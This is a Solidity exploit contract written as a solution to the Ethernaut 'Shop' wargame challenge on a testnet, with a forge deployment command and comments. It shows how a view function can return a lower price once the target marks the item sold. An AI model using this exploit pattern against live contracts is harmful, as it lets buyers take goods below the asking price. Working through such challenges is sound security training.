// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/* Marcos Broc
* Zaragoza, Spain - 13/12/2026
* Refreshing my knowledge of Solidity and smart contracts
* by solving all of the Ethernaut challenges.
*/

interface IShop {
    function buy() external;
    function isSold() external view returns (bool);
}

/**
 * > forge create ShopHack --rpc-url ${SEPOLIA_RPC_URL} --account updraft --broadcast --constructor-args ${SHOP_INSTANCE_ADDRESS}
 */
contract ShopHack {
    IShop iShop;

    constructor(address shopInstance) {
        iShop = IShop(shopInstance);
    }

    function hack() external {
        iShop.buy();
    }

    /**
     * While this is a view function, so it can't modify state, nothing prevents it from reading the state
     * from another function in order to determine its return value.
     * In this case, we read the isSold() state variable from the IShop interface.
     * The first time this function is called, isSold() will return false, so we return 100.
     * The second time this function is called, isSold() will return true, so we return 10
     * and the shop will "sell" the item to us for 10 instead of 100.
     *
     * This serves as an example of how an apparently innocent view function can be used to manipulate
     * the behavior of another contract.
     */
    function price() external view returns (uint256) {
        if (!iShop.isSold()) {
            return 100;
        } else {
            return 10;
        }
    }
}
